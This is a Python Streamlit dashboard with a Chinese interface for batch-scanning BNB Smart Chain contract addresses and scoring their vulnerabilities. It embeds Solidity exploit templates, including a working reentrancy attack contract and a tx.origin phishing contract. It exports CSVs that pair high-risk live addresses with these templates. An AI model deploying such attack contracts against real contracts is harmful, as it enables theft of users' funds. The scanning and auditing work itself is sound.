"""BSC 智能合约扫描仪表盘 - Streamlit UI"""
import streamlit as st
import pandas as pd
import json
import csv
import io
from datetime import datetime
from pathlib import Path

import sys
sys.path.insert(0, str(Path(__file__).parent.parent))

from src.db import Database
from src.scanner import Scanner
from src.report import ReportGenerator

st.set_page_config(
    page_title="BSC 合约扫描器",
    page_icon="🔍",
    layout="wide",
    initial_sidebar_state="collapsed"
)

SEV_ICON = {"critical": "🔴", "high": "🟠", "medium": "🟡", "low": "🔵", "informational": "⚪"}

# 攻击向量模板
ATTACK_VECTORS = {
    "reentrancy": {
        "desc": "重入攻击：在外部调用返回前重复进入函数，反复提取资金",
        "exploit": """// 攻击合约
contract ReentrancyAttack {
    IVulnerable target;
    constructor(address _target) { target = IVulnerable(_target); }
    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }
    receive() external payable {
        if (address(target).balance >= msg.value) {
            target.withdraw(); // 重入
        }
    }
}""",
    },
    "tx_origin": {
        "desc": "tx.origin 钓鱼：诱导合约 owner 调用恶意合约，冒充身份",
        "exploit": """// 攻击合约
contract TxOriginPhishing {
    IVulnerable target;
    constructor(address _target) { target = IVulnerable(_target); }
    // 诱导 owner 调用此函数
    function bait() external {
        target.transferOwnership(address(this)); // tx.origin == owner
    }
}""",
    },
    "bytecode_selfdestruct": {
        "desc": "合约可被销毁：SELFDESTRUCT 会清空合约代码和余额",
        "exploit": "// 如果 selfdestruct 无权限控制，任何人可调用销毁合约\n// 检查是否有 onlyOwner 修饰符保护",
    },
    "bytecode_delegatecall": {
        "desc": "代理合约风险：DELEGATECALL 在调用者上下文执行，可被恶意实现劫持",
        "exploit": "// 如果 implementation 地址可被修改且无 timelock\n// 攻击者可替换为恶意实现，窃取所有资金",
    },
    "unchecked_call": {
        "desc": "未检查外部调用返回值：call/send 失败时不会 revert",
        "exploit": "// 低级 call 返回 false 时继续执行\n// 攻击者可让 receive() revert，导致转账静默失败但状态已更新",
    },
    "access_control": {
        "desc": "权限控制缺失：关键函数缺少 onlyOwner/权限检查",
        "exploit": "// 直接调用无保护的 admin 函数\n// 例: target.setFee(9999) 或 target.mint(attacker, 1e18)",
    },
    "integer_overflow": {
        "desc": "整数溢出：Solidity <0.8.0 无自动溢出检查",
        "exploit": "// 传入极大值使余额溢出\n// 例: transfer(victim, type(uint256).max) 导致余额下溢为极大值",
    },
}


def get_db():
    if "db" not in st.session_state:
        st.session_state.db = Database()
    return st.session_state.db


def get_scanner():
    if "scanner" not in st.session_state:
        st.session_state.scanner = Scanner()
    return st.session_state.scanner


def parse_addresses(text: str) -> list[str]:
    """从文本中提取所有 0x 开头的地址"""
    import re
    return list(set(re.findall(r'0x[a-fA-F0-9]{40}', text)))


def build_vuln_export(reports: list[dict]) -> list[dict]:
    """构建高危合约导出数据（含攻击向量）"""
    rows = []
    for r in reports:
        if r.get("risk_score", 0) < 50:
            continue
        for f in r.get("findings", []):
            if f.get("severity") not in ("critical", "high"):
                continue
            rule = f.get("rule_id", "")
            attack = ATTACK_VECTORS.get(rule, {})
            rows.append({
                "address": r.get("address", ""),
                "risk_score": r.get("risk_score", 0),
                "risk_level": r.get("risk_level", ""),
                "vuln_type": rule,
                "severity": f.get("severity", ""),
                "description": f.get("description", ""),
                "line": f.get("line", ""),
                "code": f.get("code", ""),
                "attack_vector": attack.get("desc", ""),
                "exploit_template": attack.get("exploit", ""),
                "recommendation": f.get("recommendation", ""),
            })
    return rows


def render_batch_scan():
    """批量扫描区域"""
    st.subheader("📋 批量扫描")

    col1, col2 = st.columns([3, 1])
    with col1:
        addr_text = st.text_area(
            "粘贴合约地址（每行一个，或逗号分隔）",
            height=150,
            placeholder="0x55d398326f99059ff775485246999027b3197955\n0xe9e7cea3dedca5984780bafc599bd69add087d56\n..."
        )
    with col2:
        uploaded = st.file_uploader("或上传地址文件", type=["txt", "csv"])
        use_ai = st.checkbox("AI 审计", value=True, help="启用本地 Qwen 深度分析（~30s/个）")

    # 合并地址来源
    addresses = []
    if addr_text.strip():
        addresses = parse_addresses(addr_text)
    if uploaded:
        content = uploaded.read().decode("utf-8")
        addresses += parse_addresses(content)
    addresses = list(set(addresses))

    if addresses:
        st.info(f"识别到 {len(addresses)} 个合约地址")

    col1, col2 = st.columns(2)
    scan_btn = col1.button("🚀 开始批量扫描", type="primary", disabled=not addresses)
    stop_btn = col2.button("⏹️ 停止")

    if scan_btn and addresses:
        scanner = get_scanner()
        results = []
        progress = st.progress(0, text="准备扫描...")
        status = st.empty()

        for i, addr in enumerate(addresses):
            if stop_btn:
                st.warning("扫描已停止")
                break
            progress.progress((i + 1) / len(addresses), text=f"扫描 {i+1}/{len(addresses)}: {addr[:16]}...")
            status.text(f"正在扫描: {addr}")
            try:
                report = scanner.scan(addr, use_ai=use_ai, save=True)
                results.append(report)
            except Exception as e:
                results.append({"address": addr, "error": str(e), "risk_score": 0, "findings": []})

        progress.progress(1.0, text="扫描完成!")
        st.session_state["batch_results"] = results
        st.rerun()

    # 显示结果
    if "batch_results" in st.session_state:
        render_batch_results(st.session_state["batch_results"])


def render_batch_results(results: list[dict]):
    """渲染批量扫描结果"""
    st.divider()
    st.subheader(f"📊 扫描结果 ({len(results)} 个合约)")

    # 统计
    high_risk = [r for r in results if r.get("risk_score", 0) >= 50]
    errors = [r for r in results if "error" in r]

    c1, c2, c3, c4 = st.columns(4)
    c1.metric("总扫描", len(results))
    c2.metric("高危", len(high_risk))
    c3.metric("安全", len(results) - len(high_risk) - len(errors))
    c4.metric("失败", len(errors))

    # 结果表格
    rows = []
    for r in results:
        rows.append({
            "地址": r.get("address", "?"),
            "评分": r.get("risk_score", 0),
            "等级": r.get("risk_level", r.get("error", "ERROR")),
            "发现数": len(r.get("findings", [])),
            "高危": len([f for f in r.get("findings", []) if f.get("severity") in ("critical", "high")]),
        })
    df = pd.DataFrame(rows)
    df = df.sort_values("评分", ascending=False)

    st.dataframe(df, use_container_width=True, hide_index=True)

    # 高危详情展开
    if high_risk:
        st.subheader("⚠️ 高危合约详情")
        for r in sorted(high_risk, key=lambda x: x.get("risk_score", 0), reverse=True):
            addr = r.get("address", "?")
            score = r.get("risk_score", 0)
            with st.expander(f"🔴 {addr[:16]}...{addr[-8:]} — {score}/100 ({r.get('risk_level','')})"):
                for f in r.get("findings", []):
                    if f.get("severity") not in ("critical", "high"):
                        continue
                    icon = SEV_ICON.get(f.get("severity", ""), "⚪")
                    st.markdown(f"**{icon} [{f['severity'].upper()}] {f.get('rule_id', '')}**")
                    st.write(f.get("description", ""))
                    if f.get("line"):
                        st.write(f"📍 行号: {f['line']}")
                    if f.get("code"):
                        st.code(f["code"], language="solidity")

                    # 攻击向量
                    rule = f.get("rule_id", "")
                    attack = ATTACK_VECTORS.get(rule)
                    if attack:
                        st.warning(f"🗡️ 攻击向量: {attack['desc']}")
                        if attack.get("exploit"):
                            st.code(attack["exploit"], language="solidity")

                    if f.get("recommendation"):
                        st.info(f"💡 {f['recommendation']}")
                    st.divider()

    # 导出按钮
    render_export(results)


def render_export(results: list[dict]):
    """导出功能"""
    st.subheader("📥 导出")
    col1, col2, col3 = st.columns(3)

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")

    # 1. 导出全部结果 JSON
    with col1:
        all_json = json.dumps(results, indent=2, ensure_ascii=False)
        st.download_button("📥 全部结果 (JSON)", all_json,
                           f"scan_all_{ts}.json", "application/json")

    # 2. 导出高危漏洞详情 CSV
    with col2:
        vuln_rows = build_vuln_export(results)
        if vuln_rows:
            buf = io.StringIO()
            writer = csv.DictWriter(buf, fieldnames=vuln_rows[0].keys())
            writer.writeheader()
            writer.writerows(vuln_rows)
            st.download_button(
                f"📥 高危漏洞 ({len(vuln_rows)}条, CSV)",
                buf.getvalue(),
                f"vulns_{ts}.csv", "text/csv"
            )
        else:
            st.button("无高危漏洞", disabled=True)

    # 3. 导出高危地址列表
    with col3:
        high_addrs = [r["address"] for r in results if r.get("risk_score", 0) >= 50]
        if high_addrs:
            st.download_button(
                f"📥 高危地址 ({len(high_addrs)}个, TXT)",
                "\n".join(high_addrs),
                f"high_risk_addrs_{ts}.txt", "text/plain"
            )
        else:
            st.button("无高危地址", disabled=True)


def render_stats():
    """统计概览"""
    stats = get_db().get_stats()
    c1, c2, c3 = st.columns(3)
    c1.metric("总扫描数", stats["total"])
    c2.metric("高危合约", stats["high_risk"])
    c3.metric("平均风险分", f"{stats['avg_risk']:.1f}")

    if stats["total"] == 0:
        st.info("暂无数据")
        return

    d = stats["risk_dist"]
    df = pd.DataFrame({
        "等级": ["Critical", "High", "Medium", "Low", "Safe"],
        "数量": [d["critical"], d["high"], d["medium"], d["low"], d["safe"]],
    })
    st.bar_chart(df.set_index("等级"))


def main():
    st.title("🔍 BSC 智能合约扫描器")

    tab1, tab2 = st.tabs(["📋 批量扫描", "📊 统计"])
    with tab1:
        render_batch_scan()
    with tab2:
        render_stats()


if __name__ == "__main__":
    main()
